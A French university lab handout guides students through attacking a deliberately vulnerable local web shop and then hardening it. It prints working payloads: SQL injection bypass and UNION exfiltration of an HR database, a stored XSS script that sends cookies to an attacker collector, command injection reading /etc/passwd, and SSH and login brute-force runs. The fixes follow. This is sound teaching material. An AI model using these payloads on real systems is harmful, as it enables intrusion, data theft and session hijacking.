# 🛠️ LAB 9

**Module :** Introduction à la Sécurité des Systèmes (GI2)  
**Enseignant :** Pr. Mohammed NASRI  
**Objectif :** Attaquer une boutique web volontairement vulnérable (injection SQL, XSS, injection de commande, brute force), puis la corriger (requêtes préparées, bcrypt, moindre privilège, échappement + CSP, validation d'entrée, verrouillage + captcha) et savoir expliquer, pour chaque correction, où était le problème et quelle est la solution.

> **Règle :** ces techniques ne s'utilisent que dans ce lab, ou sur des systèmes pour lesquels vous avez une autorisation écrite. Ailleurs, c'est une infraction pénale. Le lab tourne entièrement en local, dans des conteneurs Docker : rien n'est exposé sur Internet.

---

# 📥 À faire avant la séance

Ces étapes demandent Internet et prennent du temps : faites-les **chez vous, avant la séance**.

### 1. Installer Docker

**Docker Desktop** (Windows, macOS) : https://www.docker.com/products/docker-desktop/ . Sous Linux : Docker Engine et le plugin `docker compose`. Aucun autre outil n'est nécessaire (les scripts d'attaque tournent dans un conteneur).

### 2. Télécharger le dossier du lab

Le lab se trouve dans le dépôt du cours, https://github.com/nasri-lab/introduction-cybersecurity , dans le dossier `labs` :
- le dossier **`lab9`** : tous les fichiers du lab, prêts à l'emploi ;
- le fichier **`lab9.md`** : cet énoncé.

1. Téléchargez le dépôt (bouton **Code › Download ZIP**, ou `git clone`) :
   ```powershell
   git clone https://github.com/nasri-lab/introduction-cybersecurity.git
   ```
2. Ouvrez un terminal **dans le dossier `lab9`** :
   ```powershell
   cd introduction-cybersecurity/labs/lab9
   ```
   Avec le ZIP, le dossier s'appelle `introduction-cybersecurity-main/labs/lab9`.

> Les commandes sont écrites pour **PowerShell** ; elles fonctionnent telles quelles sous Linux et macOS, sauf quand une variante bash est indiquée.

### 3. Démarrer et vérifier

```powershell
docker compose up -d --build
docker compose ps
```
→ **`injlab-db`, `injlab-web`, `injlab-attaquant` à l'état `running`.**

Attendez ~20 s que MySQL finisse son initialisation (la première fois) :
```powershell
docker compose logs db | findstr "ready for connections"   # PowerShell
docker compose logs db | grep "ready for connections"      # bash
```

| Adresse | Rôle |
|---|---|
| http://localhost:8080 | La boutique **ShopLab** (la cible) |
| http://localhost:8081/cookies.php | Cookies récoltés par l'attaquant |
| `ssh -p 2222 <user>@localhost` | Service SSH de la cible |

Comptes applicatifs (pour référence) : `admin`, `alice`, `bob`, `carla`, `david`.
Vous ne connaissez **pas** leurs mots de passe : c'est tout l'intérêt.

---

# Exercice 1 — Hack

Vous jouez l'attaquant. Reproduisez chaque étape et **notez ce que vous obtenez** : l'exercice 2 corrigera chaque faille.

---

### 1. Contourner le formulaire de connexion (injection SQL)

Rendez-vous sur **Connexion** (`/login.php`). La requête d'authentification concatène votre saisie :
```sql
SELECT username, role FROM utilisateurs
WHERE username = '<saisie>' AND password = '<md5(saisie)>'
```

Dans le champ **Nom d'utilisateur**, saisissez (mot de passe laissé **vide**) :
```
' OR '1'='1' -- 
```
> ⚠️ Gardez l'**espace** après `--` (commentaire MySQL).

→ **Vous êtes connecté en `admin`.** Le lien **Admin** apparaît ; ouvrez `/admin.php`.

**Questions.** Pourquoi `' OR '1'='1' -- ` renvoie-t-il une ligne ? Testez `admin' -- ` : que se passe-t-il ? Notez l'erreur SQL affichée quand vous saisissez juste `'`.

---

### 2. Recherche → UNION et exfiltration d'une autre base

Rendez-vous sur **Recherche** (`/recherche.php`). La requête est :
```sql
SELECT nom, description FROM produits WHERE nom LIKE '%<saisie>%'
```

**a) Nombre de colonnes**
```
clavier' ORDER BY 2 -- 
clavier' ORDER BY 3 -- 
```
→ **`ORDER BY 3` déclenche une erreur** : il y a **2** colonnes.

**b) Exfiltrer les utilisateurs** (même base)
```
zzz' UNION SELECT username, password FROM utilisateurs -- 
```
→ **La liste des comptes et de leurs hash MD5 s'affiche.**

**c) Découvrir les autres bases**
```
zzz' UNION SELECT schema_name, '' FROM information_schema.schemata -- 
```
→ Vous voyez notamment la base **`rh`**.

**d) Exfiltrer la base RH** (autre base, car le compte SQL est sur-privilégié)
```
zzz' UNION SELECT nom, rib FROM rh.employes -- 
zzz' UNION SELECT nom, CONCAT(cin,' | ',salaire) FROM rh.employes -- 
```
→ **Noms, RIB, CIN et salaires** sortent d'une base qui n'a rien à voir avec la boutique.

**Questions.** Notez tous les hash récupérés. Pourquoi l'appli peut-elle lire la base `rh` ?

---

### 3. Casser les mots de passe MD5

Les mots de passe sont stockés en **MD5 non salé**. Récupérez les hash de l'étape 2b et cassez-les :
- **En ligne** : collez un hash sur un service de rainbow tables (ex. crackstation.net).
- **Hors ligne** (optionnel) : `hashcat -m 0` ou `john --format=raw-md5` avec un dictionnaire.

→ **Vous retrouvez les mots de passe en clair** (ex. `admin` → `password`).

**Question.** Pourquoi le MD5 non salé tombe-t-il en quelques secondes ?

---

### 4. XSS stockée et vol de session

Rendez-vous sur **Livre d'or** (`/commentaires.php`). Les messages sont affichés **tels quels**. Publiez :
```html
<script>new Image().src='http://localhost:8081/collect.php?c='+encodeURIComponent(document.cookie)</script>
```

Le cookie de session **n'est pas `HttpOnly`** : il part chez l'attaquant à chaque visite du livre d'or.

**Simuler la victime admin.** Dans un autre navigateur (ou en navigation privée) : connectez-vous en `admin` (étape 1) puis ouvrez le livre d'or.

**Côté attaquant.** Ouvrez http://localhost:8081/cookies.php → **vous voyez le `PHPSESSID` de l'admin.**

**Rejeu de la session**, sans mot de passe :
```bash
curl -b "PHPSESSID=<valeur volée>" http://localhost:8080/admin.php
```
→ **La console admin répond** : la session est détournée.

**Questions.** Qu'est-ce qui a rendu le cookie lisible par JavaScript ? Que change `HttpOnly` ?

---

### 5. Injection de commande et lecture de /etc/passwd

Rendez-vous sur **Diagnostic** (`/diag.php`). L'outil exécute `ping -c 1 <cible>`. Saisissez :
```
127.0.0.1 ; id
127.0.0.1 ; cat /etc/passwd
```
→ **La sortie de `id` puis `/etc/passwd`** s'affichent : vous listez les utilisateurs système (`alice`, `bob`, `carla`, `david`, `webadmin`, `backup`…). Copiez la sortie `/etc/passwd` pour l'étape suivante.

**Question.** Quelle partie de la saisie a permis d'enchaîner une 2ᵉ commande ?

---

### 6. Brute force SSH avec les comptes trouvés (script Python)

`brute_ssh.py` lit les comptes du `/etc/passwd` récupéré et teste un dictionnaire sur le SSH de la cible :
```powershell
# copier le /etc/passwd récupéré dans le conteneur attaquant
docker compose cp passwd.txt attaquant:/tmp/passwd.txt
# lancer l'attaque (cible interne : web:22)
docker compose exec attaquant python3 /scripts/brute_ssh.py /tmp/passwd.txt
```
→ **Plusieurs comptes tombent** (`alice:soleil`, `bob:azerty`, …). Le compte `backup` **résiste** (mot de passe fort).

**Question.** Pourquoi réutiliser les comptes de `/etc/passwd` est-il efficace ?

---

### 7. Brute force du formulaire de connexion

Le formulaire n'a **aucune** limite de tentatives :
```powershell
docker compose exec attaquant python3 /scripts/brute_login.py --user alice
```
→ **Le mot de passe d'`alice` est trouvé** en quelques essais.

**Question.** Combien de requêtes ont suffi ? Qu'est-ce qui n'a rien ralenti ?

---

# Exercice 2 — Fix (renforcement en profondeur)

Les fichiers corrigés sont dans **`web/app-fix/`**. Déposez-les dans le conteneur, puis rejouez l'attaque pour **prouver** qu'elle échoue.

> Déploiement d'un fichier corrigé :
> ```powershell
> docker compose cp web/app-fix/<fichier> web:/var/www/html/<fichier>
> ```

---

### Fix 1 & 2 — Injection SQL : requêtes préparées
```powershell
docker compose cp web/app-fix/inc.php       web:/var/www/html/inc.php
docker compose cp web/app-fix/login.php     web:/var/www/html/login.php
docker compose cp web/app-fix/recherche.php web:/var/www/html/recherche.php
```
Rejouez `' OR '1'='1' -- ` et les payloads UNION → **plus de contournement, plus d'exfiltration.**

> **Bilan du fix : injection SQL**
> - **Problème :** la saisie était concaténée dans la requête.
> - **Cause :** mélange entre le code (SQL) et les données (saisie).
> - **Solution :** **requêtes préparées** (`mysqli_prepare` + `bind_param`) : la base reçoit la structure de la requête séparément des valeurs.

---

### Fix — Base de données : moindre privilège
```powershell
docker compose exec -T db mysql -uroot -prootpass < web/app-fix/fix-droits.sql
```
Rejouez `zzz' UNION SELECT nom, rib FROM rh.employes -- ` → **« access denied » sur `rh`** : même injectée, il n'y a plus rien à voler côté RH.

> **Bilan du fix : moindre privilège**
> - **Problème :** une faille sur l'appli donnait accès à **toutes** les bases.
> - **Cause :** compte MySQL sur-privilégié (droits sur `app` **et** `rh`).
> - **Solution :** droits minimaux (`SELECT/INSERT/UPDATE/DELETE` sur `app` seulement), cloisonnement des bases.

---

### Fix 3 — Mots de passe : MD5 → bcrypt
```powershell
docker compose exec -T db mysql -uroot -prootpass app < web/app-fix/fix-motdepasse.sql
```
(La version corrigée de `login.php` vérifie avec `password_verify`.) → **Même volés, les hash ne se cassent plus** au dictionnaire en temps raisonnable.

> **Bilan du fix : stockage des mots de passe**
> - **Problème :** MD5 non salé, cassable instantanément.
> - **Cause :** fonction rapide + pas de sel → rainbow tables.
> - **Solution :** **bcrypt** (salé, lent), via `password_hash` / `password_verify`.

---

### Fix 4 — XSS & vol de session
`inc.php` (déjà déployé) pose le cookie `HttpOnly` + `SameSite` + un en-tête **CSP** ; déployez aussi :
```powershell
docker compose cp web/app-fix/commentaires.php web:/var/www/html/commentaires.php
```
Republiez le payload `<script>…</script>` → **le script s'affiche comme du texte** et ne peut plus lire le cookie.

> **Bilan du fix : XSS**
> - **Problème :** message affiché tel quel + cookie lisible en JS.
> - **Cause :** pas d'échappement en sortie ; cookie sans `HttpOnly`.
> - **Solution :** **échappement de sortie** (`htmlspecialchars`), cookie `HttpOnly` + `SameSite`, et **CSP** en défense en profondeur.

---

### Fix 5 — Injection de commande
```powershell
docker compose cp web/app-fix/diag.php web:/var/www/html/diag.php
```
Rejouez `127.0.0.1 ; cat /etc/passwd` → **« Cible invalide »** : l'entrée est validée (IP/nom d'hôte) et l'argument échappé.

> **Bilan du fix : injection de commande**
> - **Problème :** la saisie partait telle quelle au shell.
> - **Cause :** concaténation dans une commande système.
> - **Solution :** **validation stricte** (liste blanche IP/hôte) + argument échappé (`escapeshellarg`). Idéalement, éviter le shell.

---

### Fix 6 & 7 — Brute force : verrouillage + captcha
La correction du login (déjà déployée) compte les échecs **par IP** : captcha après 3 essais, **verrouillage 60 s** après 5.
```powershell
docker compose exec attaquant python3 /scripts/brute_login.py --user alice
```
→ **Le script est bloqué** avant de trouver le mot de passe.

> **Bilan du fix : brute force**
> - **Problème :** essais illimités, aussi vite que le réseau le permet.
> - **Cause :** aucune limite côté serveur.
> - **Solution :** **limitation de tentatives** (verrouillage temporaire) + **captcha**, comptés sur une clé que l'attaquant ne peut pas réinitialiser (IP), et `password_verify` (lent) qui ralentit chaque essai.
> - *Pour SSH :* auth par clés (pas de mot de passe), `fail2ban`, pas de mots de passe faibles.

---

## À rendre

1. Pour chaque attaque de l'exercice 1 : le payload et une **capture d'écran** du résultat (login admin, données RH, cookie volé, `/etc/passwd`, comptes SSH cassés).
2. Les hash MD5 récupérés et les mots de passe retrouvés.
3. La preuve, pour chaque fix, que l'attaque **échoue** après correction.
4. Pour chaque correction, **en vos propres mots** : où était le problème, pourquoi, et quelle est la solution.

**Nettoyage :**
```powershell
docker compose down -v
```

---

## Annexe — fichiers du lab

```
lab9/
├── docker-compose.yml
├── db/
│   ├── Dockerfile
│   └── init.sql
├── web/
│   ├── Dockerfile
│   ├── entrypoint.sh
│   ├── app/            (version vulnérable — exercice 1)
│   │   ├── inc.php  index.php  login.php  logout.php  admin.php
│   │   ├── recherche.php  commentaires.php  diag.php  style.css
│   └── app-fix/        (version corrigée — exercice 2)
│       ├── inc.php  login.php  recherche.php  commentaires.php  diag.php
│       ├── fix-droits.sql  fix-motdepasse.sql
└── attaquant/
    ├── Dockerfile  collect.php  cookies.php
    ├── brute_ssh.py  brute_login.py  passwords.txt
```
